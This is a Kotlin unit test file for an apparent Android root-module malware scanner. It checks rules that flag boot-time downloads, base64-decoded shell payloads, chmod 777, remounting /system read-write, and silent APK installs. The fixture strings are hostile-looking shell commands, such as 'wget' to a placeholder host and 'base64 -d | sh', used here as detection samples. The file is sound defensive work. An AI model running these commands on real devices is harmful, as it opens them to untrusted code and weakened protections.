package dev.tomoeisozaki.modguard.core.rules

import dev.tomoeisozaki.modguard.core.model.ModuleInfo
import dev.tomoeisozaki.modguard.core.model.ModuleInventory
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

class BuiltinRulesTest {

    private fun contextWithScripts(
        scripts: Map<String, String>,
        moduleInfo: ModuleInfo? = COMPLETE_INFO,
        systemBinaries: List<String> = emptyList(),
        zipSha: String = "deadbeef",
        knownGood: Set<String> = emptySet(),
    ) = ScanContext(
        moduleInfo = moduleInfo,
        inventory = ModuleInventory(scripts = scripts, systemBinaries = systemBinaries),
        zipSha256 = zipSha,
        hasModuleProp = moduleInfo != null,
        knownGoodHashes = knownGood,
    )

    // --- NET_FETCH_ON_BOOT ---

    @Test
    fun `net fetch flag wget di service_sh`() {
        val ctx = contextWithScripts(mapOf("service.sh" to "wget -O /tmp/x http://a.b/x\n"))
        val f = NetFetchOnBootRule.evaluate(ctx, NetFetchOnBootRule.defaultWeight)
        assertEquals(1, f.size)
        assertEquals("service.sh", f[0].file)
        assertEquals(1, f[0].line)
    }

    @Test
    fun `net fetch tidak flag wget di customize_sh (install-time)`() {
        val ctx = contextWithScripts(mapOf("customize.sh" to "wget http://a.b/x\n"))
        assertTrue(NetFetchOnBootRule.evaluate(ctx, 40).isEmpty())
    }

    @Test
    fun `net fetch tidak flag script bersih`() {
        val ctx = contextWithScripts(mapOf("service.sh" to "echo halo\nsleep 1\n"))
        assertTrue(NetFetchOnBootRule.evaluate(ctx, 40).isEmpty())
    }

    // --- OBFUSCATED_PAYLOAD ---

    @Test
    fun `obfuscated flag base64 decode`() {
        val ctx = contextWithScripts(mapOf("service.sh" to "echo abc | base64 -d | sh\n"))
        assertEquals(1, ObfuscatedPayloadRule.evaluate(ctx, 50).size)
    }

    @Test
    fun `obfuscated tidak flag base64 encode biasa`() {
        val ctx = contextWithScripts(mapOf("service.sh" to "echo abc | base64\n"))
        assertTrue(ObfuscatedPayloadRule.evaluate(ctx, 50).isEmpty())
    }

    // --- NEW_SYSTEM_BINARY ---

    @Test
    fun `system binary flag per path`() {
        val ctx = contextWithScripts(
            scripts = emptyMap(),
            systemBinaries = listOf("system/bin/a", "system/xbin/b"),
        )
        val f = NewSystemBinaryRule.evaluate(ctx, 25)
        assertEquals(2, f.size)
    }

    // --- SUSPICIOUS_SHELL ---

    @Test
    fun `suspicious shell flag chmod 777 dan remount`() {
        val ctx = contextWithScripts(
            mapOf("post-fs-data.sh" to "chmod 777 /data\nmount -o remount,rw /system\n"),
        )
        assertEquals(2, SuspiciousShellRule.evaluate(ctx, 20).size)
    }

    // --- EXTERNAL_APK_INSTALL ---

    @Test
    fun `apk install flag pm install`() {
        val ctx = contextWithScripts(mapOf("service.sh" to "pm install /sdcard/x.apk\n"))
        assertEquals(1, ExternalApkInstallRule.evaluate(ctx, 45).size)
    }

    // --- PROP_INCOMPLETE ---

    @Test
    fun `prop incomplete flag saat author kosong`() {
        val info = ModuleInfo("x", "X", "1", 1, author = null, description = null)
        val ctx = contextWithScripts(emptyMap(), moduleInfo = info)
        assertEquals(1, PropIncompleteRule.evaluate(ctx, 10).size)
    }

    @Test
    fun `prop incomplete flag saat module_prop tidak ada`() {
        val ctx = contextWithScripts(emptyMap(), moduleInfo = null)
        assertEquals(1, PropIncompleteRule.evaluate(ctx, 10).size)
    }

    @Test
    fun `prop lengkap tidak diflag`() {
        val ctx = contextWithScripts(emptyMap(), moduleInfo = COMPLETE_INFO)
        assertTrue(PropIncompleteRule.evaluate(ctx, 10).isEmpty())
    }

    // --- KNOWN_GOOD ---

    @Test
    fun `known good mengurangi lewat bobot negatif`() {
        val ctx = contextWithScripts(emptyMap(), zipSha = "abc123", knownGood = setOf("abc123"))
        val f = KnownGoodRule.evaluate(ctx, KnownGoodRule.defaultWeight)
        assertEquals(1, f.size)
        assertEquals(-30, f[0].weight)
    }

    companion object {
        private val COMPLETE_INFO = ModuleInfo(
            id = "demo", name = "Demo", version = "1.0", versionCode = 1,
            author = "Tomoe", description = "ok",
        )
    }
}
